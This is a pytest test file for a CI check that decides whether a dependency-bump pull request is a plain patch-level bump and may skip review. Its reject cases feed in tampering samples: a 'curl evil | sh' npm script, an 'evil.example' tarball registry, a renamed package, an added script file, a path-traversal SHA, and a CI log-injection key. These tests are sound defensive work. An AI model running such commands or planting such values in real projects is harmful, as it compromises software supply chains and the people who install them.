"""harness/boring_bump.py: which diffs count as a patch-level dependency bump.

Every case starts from the real PR #5363 files and changes one thing. Each reject case
asserts the exact reason, so it can only pass through its own check.
"""
from __future__ import annotations

import json
import os
import subprocess
import sys

import pytest

HARNESS_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, HARNESS_ROOT)
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import boring_fake
from harness import boring_bump

BASE_PKG, HEAD_PKG, BASE_LOCK, HEAD_LOCK = boring_fake.manifests()
GOOD_HASH = "sha512-" + "A" * 86 + "=="
WS_HASH = json.loads('"' + HEAD_LOCK.split('"ws": ["ws@8.23.4"')[1].split('"sha512-')[1]
                     .split('"')[0] + '"')


def _swap(text, old, new, count=1):
    assert text.count(old) == count, (old, text.count(old))
    return text.replace(old, new)


def _reason(base_pkg=BASE_PKG, head_pkg=HEAD_PKG, base_lock=BASE_LOCK, head_lock=HEAD_LOCK):
    with pytest.raises(boring_bump.NotBoring) as exc:
        boring_bump.compare_manifests(base_pkg, head_pkg, base_lock, head_lock)
    return str(exc.value)


def _bump_js_yaml(version):
    """The head files with js-yaml at `version` in all three places."""
    pkg = _swap(HEAD_PKG, '"js-yaml": "3.15.3"', f'"js-yaml": "{version}"')
    lock = _swap(HEAD_LOCK, '"js-yaml": "3.15.3"', f'"js-yaml": "{version}"')
    return {"head_pkg": pkg, "head_lock": _swap(lock, "js-yaml@3.15.3", f"js-yaml@{version}")}


# -- the files -----------------------------------------------------------------------


def test_pr5363_fixture_is_exempt():
    assert boring_bump.compare_manifests(BASE_PKG, HEAD_PKG, BASE_LOCK, HEAD_LOCK) is None


@pytest.mark.parametrize("old,new,ok", [
    ("^1.2.3", "^1.2.4", True), ("~1.2.3", "~1.2.4", True), ("1.2.9", "1.2.10", True),
    ("0.0.1", "0.0.2", True), ("1.2.3", "1.2.3", False), ("^1.2.3", "~1.2.4", False),
    ("1.2.3", "^1.2.4", False), ("1.2.3", "1.3.4", False), ("1.2.3", "2.2.4", False),
])
def test_patch_step_accepts_same_prefix_only(old, new, ok):
    assert boring_bump.patch_step(old, new) is ok


@pytest.mark.parametrize("bad", ["1.2", "1.2.3-beta.1", "v1.2.4", "01.2.4", ">=1.2.4", "1.2.x",
                                 "npm:ws@1.2.4", "1.2.4 ", "1.2.4\n", 124])
def test_patch_step_near_misses(bad):
    assert boring_bump.patch_step("1.2.3", "1.2.4") is True
    assert boring_bump.patch_step("1.2.3", bad) is False
    assert boring_bump.patch_step(bad, "1.2.9") is False


def test_added_package_requires_review():
    pkg = _swap(HEAD_PKG, '"overrides": {', '"overrides": {\n    "left-pad": "1.0.0",')
    assert _reason(head_pkg=pkg) == "package.json overrides: key added or removed"
    lock = _swap(HEAD_LOCK, '  "packages": {',
                 '  "packages": {\n    "left-pad": ["left-pad@1.0.0", "", {}, "%s"],' % GOOD_HASH)
    assert _reason(head_lock=lock) == "bun.lock packages: key added or removed"


def test_removed_package_requires_review():
    pkg = _swap(HEAD_PKG, '    "ws": "8.23.4",\n', "")
    assert _reason(head_pkg=pkg) == "package.json overrides: key added or removed"
    line = next(ln for ln in HEAD_LOCK.split("\n") if ln.startswith('    "ws": ["ws@'))
    assert _reason(head_lock=_swap(HEAD_LOCK, line, "")) \
        == "bun.lock packages: key added or removed"


def test_renamed_package_requires_review():
    lock = _swap(HEAD_LOCK, '["ws@8.23.4"', '["evil-ws@8.23.4"')
    assert _reason(head_lock=lock) == "lock ws: package name changed"


def test_minor_bump_requires_review():
    assert _reason(**_bump_js_yaml("3.16.3")) \
        == "package.json overrides: js-yaml is not a patch step"


def test_major_bump_requires_review():
    assert _reason(**_bump_js_yaml("4.15.3")) \
        == "package.json overrides: js-yaml is not a patch step"


def test_lock_entry_minor_bump_requires_review():
    lock = _swap(HEAD_LOCK, '["ws@8.23.4"', '["ws@8.24.4"')
    assert _reason(head_lock=lock) == "lock ws: not a patch step"


def test_downgrade_requires_review():
    assert _reason(**_bump_js_yaml("3.15.1")) \
        == "package.json overrides: js-yaml is not a patch step"


def test_changed_range_prefix_requires_review():
    pkg = _swap(HEAD_PKG, '"ws": "8.23.4"', '"ws": "^8.23.4"')
    assert _reason(head_pkg=pkg) == "package.json overrides: ws is not a patch step"


def test_hash_changed_with_version_kept_requires_review():
    line = next(ln for ln in HEAD_LOCK.split("\n") if ln.startswith('    "yaml": ')
                or ln.startswith('    "axe-core": '))
    swapped = line[:line.index('"sha512-')] + f'"{GOOD_HASH}"],'
    name = line.split('"')[1]
    assert _reason(head_lock=_swap(HEAD_LOCK, line, swapped)) \
        == f"lock {name}: hash changed while the version stayed"


def test_version_changed_with_hash_kept_requires_review():
    old = BASE_LOCK.split('"ws": ["ws@8.23.1"')[1].split('"sha512-')[1].split('"')[0]
    assert _reason(head_lock=_swap(HEAD_LOCK, WS_HASH, old)) \
        == "lock ws: version changed while the hash stayed"


def test_non_default_registry_url_requires_review():
    lock = _swap(HEAD_LOCK, '["ws@8.23.4", ""', '["ws@8.23.4", "https://evil.example/ws.tgz"')
    assert _reason(head_lock=lock) == "lock ws: non-default registry"


@pytest.mark.parametrize("bad", ["sha512-abc==", "sha1-" + "A" * 86 + "==",
                                 GOOD_HASH + "\\n", "sha512-" + "A" * 87 + "="])
def test_malformed_hash_requires_review(bad):
    lock = _swap(HEAD_LOCK, f"sha512-{WS_HASH}", bad)
    assert _reason(head_lock=lock) == "lock ws: malformed sha512 hash"


def test_changed_dependency_map_requires_review():
    lock = _swap(HEAD_LOCK, '["js-yaml@3.15.3", "", { "dependencies": { "argparse": "^1.0.7"',
                 '["js-yaml@3.15.3", "", { "dependencies": { "argparse": "^1.0.8"')
    assert _reason(head_lock=lock) == "lock js-yaml: dependency map changed"


def test_changed_scripts_key_requires_review():
    pkg = _swap(HEAD_PKG, '"test:e2e": "bunx playwright test"', '"test:e2e": "curl evil | sh"')
    assert _reason(head_pkg=pkg) == "package.json: scripts changed"


def test_lock_and_package_disagree_requires_review():
    lock = _swap(HEAD_LOCK, '    "ws": "8.23.4",', '    "ws": "8.23.3",')
    assert _reason(head_lock=lock) == "bun.lock and package.json change different versions"


def test_lock_entry_of_an_unknown_shape_requires_review():
    lock = _swap(HEAD_LOCK, '["ws@8.23.4", "", {', '["ws@8.23.4", "", "extra", {')
    assert _reason(head_lock=lock) == "lock ws: unknown entry shape"


def test_duplicate_json_key_requires_review():
    pkg = _swap(HEAD_PKG, '"ws": "8.23.4"', '"ws": "9.0.0",\n    "ws": "8.23.4"')
    assert _reason(head_pkg=pkg) == "duplicate JSON key"
    lock = _swap(HEAD_LOCK, '    "ws": "8.23.4",', '    "ws": "9.0.0",\n    "ws": "8.23.4",')
    assert _reason(head_lock=lock) == "duplicate JSON key"


def test_trailing_comma_inside_string_is_kept():
    text = '{"a": "x,}y", "b": ["q\\",]", ], }'
    assert boring_bump._load(text, "bun.lock", lock=True) == {"a": "x,}y", "b": ['q",]']}
    with pytest.raises(boring_bump.NotBoring, match="^bun.lock does not parse$"):
        boring_bump._load('{"a": 1, // note\n}', "bun.lock", lock=True)


# -- the GitHub reads ----------------------------------------------------------------


def _routes(**kw):
    return boring_fake.routes(BASE_PKG, HEAD_PKG, BASE_LOCK, HEAD_LOCK, **kw)


def _classify(routes, **kw):
    kw.setdefault("delays", ())
    return boring_bump.classify_pr(routes.__getitem__, boring_fake.REPO, boring_fake.PR, **kw)


def _refused(got, reason):
    assert (got["boring"], got["error"], got["reason"]) == (False, False, reason)


WRONG_FILES = "the changed files are not package.json and bun.lock"


def test_classify_pr5363_reads_are_boring():
    for head in (None, boring_fake.HEAD_SHA):
        assert _classify(_routes(), head=head) == {
            "boring": True, "error": False, "reason": "patch-level dependency bump",
            "tree": boring_fake.HEAD_ROOT, "head": boring_fake.HEAD_SHA}


def test_third_file_requires_review():
    routes = _routes()
    routes[boring_fake.PULL]["changed_files"] = 3
    _refused(_classify(routes), "diff does not hold exactly two files")

    def root_file(root, ibl5):
        root["README.md"]["sha"] = "d1" * 20
    _refused(_classify(_routes(head_tree_edit=root_file)), "a file outside ibl5 changed")

    def added_root_file(root, ibl5):
        root["evil.sh"] = {"mode": "100755", "type": "blob", "sha": "d1" * 20}
    _refused(_classify(_routes(head_tree_edit=added_root_file)), "a file outside ibl5 changed")

    def ibl5_file(root, ibl5):
        ibl5["index.php"]["sha"] = "d1" * 20
    _refused(_classify(_routes(head_tree_edit=ibl5_file)), WRONG_FILES)


@pytest.mark.parametrize("mode", ["100755", "120000"])
@pytest.mark.parametrize("name", ["package.json", "bun.lock"])
def test_file_mode_change_or_symlink_requires_review(name, mode):
    def edit(root, ibl5):
        ibl5[name]["mode"] = mode
    _refused(_classify(_routes(head_tree_edit=edit)),
             f"{name} is not a plain file on both sides")


def test_ibl5_symlink_requires_review():
    def edit(root, ibl5):
        root["ibl5"].update(mode="120000", type="blob")
    _refused(_classify(_routes(head_tree_edit=edit)), "ibl5 is not a plain directory")


def test_missing_file_requires_review():
    def edit(root, ibl5):
        del ibl5["bun.lock"]
        ibl5["index.php"]["sha"] = "d1" * 20
    _refused(_classify(_routes(head_tree_edit=edit)), WRONG_FILES)

    def only_gone(root, ibl5):
        del ibl5["bun.lock"]
    _refused(_classify(_routes(head_tree_edit=only_gone)),
             "bun.lock is not a plain file on both sides")


def test_lock_only_diff_requires_review():
    routes = boring_fake.routes(BASE_PKG, BASE_PKG, BASE_LOCK, HEAD_LOCK)
    _refused(_classify(routes), WRONG_FILES)
    assert _reason(head_pkg=BASE_PKG) == "package.json has no version change"


@pytest.mark.parametrize("path", sorted(p for p in _routes() if p != boring_fake.COMMENTS))
def test_api_failure_requires_review(path):
    got = _classify(_routes(drop=(path,)))
    assert (got["boring"], got["error"]) == (False, True)
    assert got["reason"] == f"read failed: {path}"


def test_empty_diff_requires_review():
    routes = boring_fake.routes(BASE_PKG, BASE_PKG, BASE_LOCK, BASE_LOCK)
    _refused(_classify(routes), WRONG_FILES)
    routes[boring_fake.PULL]["changed_files"] = 0
    _refused(_classify(routes), "diff does not hold exactly two files")


@pytest.mark.parametrize("value", [True, None])
@pytest.mark.parametrize("sha", [boring_fake.BASE_ROOT, boring_fake.HEAD_ROOT,
                                 boring_fake.BASE_DIR, boring_fake.HEAD_DIR])
def test_truncated_tree_requires_review(sha, value):
    routes = _routes()
    routes[boring_fake.tree_path(sha)]["truncated"] = value
    _refused(_classify(routes), "git tree is truncated")


def test_blob_sha_mismatch_requires_review():
    routes = _routes()
    routes[boring_fake.blob_path(HEAD_LOCK)] = routes[boring_fake.blob_path(BASE_LOCK)]
    _refused(_classify(routes), "git blob does not match its SHA")


def test_head_sha_mismatch_requires_review():
    _refused(_classify(_routes(), head="e" * 40), "head SHA moved")


def test_non_master_base_requires_review():
    _refused(_classify(_routes(base_ref="feature")), "base branch is not master")


def test_fork_head_requires_review():
    routes = _routes()
    routes[boring_fake.PULL]["head"]["repo"] = {"full_name": "stranger/IBL5"}
    _refused(_classify(routes), "head branch is not in this repo")


def test_unexpected_shape_requires_review():
    routes = _routes()
    routes[boring_fake.PULL]["head"]["repo"] = None  # a deleted fork
    _refused(_classify(routes), "unexpected shape (TypeError)")
    routes = _routes()
    routes[boring_fake.PULL]["head"]["sha"] = "../../../evil"
    _refused(_classify(routes), "malformed git SHA")


@pytest.mark.parametrize("env,slept", [(None, [2.0, 5.0]), ("", []), ("1", [1.0]),
                                       ("soon", [2.0, 5.0]), ("-1", [2.0, 5.0])])
def test_retry_delays_unset_and_empty(monkeypatch, env, slept):
    if env is None:
        monkeypatch.delenv("IBL5_GH_RETRY_DELAYS", raising=False)
    else:
        monkeypatch.setenv("IBL5_GH_RETRY_DELAYS", env)
    sleeps, calls = [], []
    monkeypatch.setattr(boring_bump.time, "sleep", sleeps.append)

    def read(path):
        calls.append(path)
        raise OSError("down")

    got = boring_bump.classify_pr(read, boring_fake.REPO, boring_fake.PR)
    assert got["error"] is True
    assert (sleeps, len(calls)) == (slept, len(slept) + 1)


def test_retry_recovers_from_one_failed_read():
    routes, failed = _routes(), []

    def read(path):
        if path == boring_fake.COMPARE and not failed:
            failed.append(path)
            raise OSError("blip")
        return routes[path]

    assert boring_bump.classify_pr(read, boring_fake.REPO, boring_fake.PR,
                                   delays=(0,))["boring"] is True


def _cli(tmp_path, *args, routes=None):
    shim = boring_fake.write_shim(tmp_path, _routes() if routes is None else routes)
    return subprocess.run([sys.executable, "-I", boring_bump.__file__, *args],
                          capture_output=True, text=True, stdin=subprocess.DEVNULL,
                          env={**os.environ, "GH_API_CMD": f"{shim} api",
                               "IBL5_GH_RETRY_DELAYS": ""})


def test_cli_isolated_mode_and_bad_flags(tmp_path):
    good = ["classify", f"--repo={boring_fake.REPO}", "--pr=5363",
            f"--head={boring_fake.HEAD_SHA}"]
    r = _cli(tmp_path, *good)
    assert (r.returncode, r.stderr) == (0, "")
    assert json.loads(r.stdout) == _classify(_routes(), head=boring_fake.HEAD_SHA)
    for bad in ("--bogus", "--head=xyz", "--pr=1a", "--repo=nope", "--pr=5363\n"):
        r = _cli(tmp_path, *good, bad)
        assert (r.returncode, r.stdout) == (2, ""), bad


def test_cli_reason_cannot_start_a_new_log_line(tmp_path):
    pkg = _swap(HEAD_PKG, '"js-yaml": "3.15.3"', '"js-yaml": "3.15.3",\n "x\\n::error::y": "1"')
    base = _swap(BASE_PKG, '"js-yaml": "3.15.2"', '"js-yaml": "3.15.2",\n "x\\n::error::y": "0"')
    r = _cli(tmp_path, "classify", f"--repo={boring_fake.REPO}", "--pr=5363",
             routes=boring_fake.routes(base, pkg, BASE_LOCK, HEAD_LOCK))
    assert r.returncode == 0 and json.loads(r.stdout)["boring"] is False
    assert r.stderr == ("REVIEW: not exempt, package.json overrides: x?::error::y "
                        "is not a patch step\n")


PR_FP, OTHER_FP = "a" * 40, "b" * 40
EARLIER_REVIEW = "an earlier review reported findings or a degraded review"


def _exempt_with(monkeypatch, tmp_path, live_fp, held, clean_fp=OTHER_FP):
    """The `exempt` answer on the good PR, with a held marker followed by a clean one, both from
    other trees. `live_fp` is the PR's own diff fingerprint."""
    rd = boring_bump._review_done()
    calls = []

    def fingerprint(*args, **kw):
        calls.append((args, kw))
        return live_fp
    monkeypatch.setattr(rd, "diff_fingerprint", fingerprint)
    monkeypatch.setattr(boring_bump, "_review_done", lambda: rd)
    bodies = [rd.marker_body("1" * 40, *held), rd.marker_body("2" * 40, 0, 0, 0, clean_fp)]
    shim = boring_fake.write_shim(tmp_path, _routes(
        comments=[{"author_association": "OWNER", "body": b} for b in bodies]))
    monkeypatch.setenv("GH_API_CMD", f"{shim} api")
    monkeypatch.setenv("IBL5_GH_RETRY_DELAYS", "")
    found = boring_bump.classify_pr(boring_bump.gh_reader(), boring_fake.REPO,
                                    boring_fake.PR, delays=())
    assert found["boring"] is True, found
    return boring_bump._with_comments(found, boring_fake.REPO, boring_fake.PR), calls, rd


@pytest.mark.parametrize("held", [(0, 0, 1, PR_FP), (1, 1, 0, PR_FP)],
                         ids=["degraded", "unanchored"])
def test_exempt_sees_a_held_marker_with_the_same_diff(monkeypatch, tmp_path, held):
    out, calls, rd = _exempt_with(monkeypatch, tmp_path, PR_FP, held)
    assert (out["exempt"], out["reason"]) == (False, EARLIER_REVIEW)
    assert calls == [((boring_fake.REPO, "master", boring_fake.HEAD_SHA),
                      {"root": rd.REPO_ROOT})]


def test_exempt_ignores_a_held_marker_for_another_diff(monkeypatch, tmp_path):
    out, calls, _ = _exempt_with(monkeypatch, tmp_path, "c" * 40, (0, 0, 1, PR_FP))
    assert out["exempt"] is True and len(calls) == 1


def test_exempt_fails_closed_when_the_fingerprint_is_unreadable(monkeypatch, tmp_path):
    out, _, _ = _exempt_with(monkeypatch, tmp_path, None, (0, 0, 1, PR_FP))
    assert (out["exempt"], out["error"], out["reason"]) == (
        False, True, "PR diff fingerprint unreadable")


def test_exempt_skips_the_fingerprint_without_a_held_marker(monkeypatch, tmp_path):
    out, calls, _ = _exempt_with(monkeypatch, tmp_path, None, (0, 0, 0, PR_FP))
    assert out["exempt"] is True and calls == []
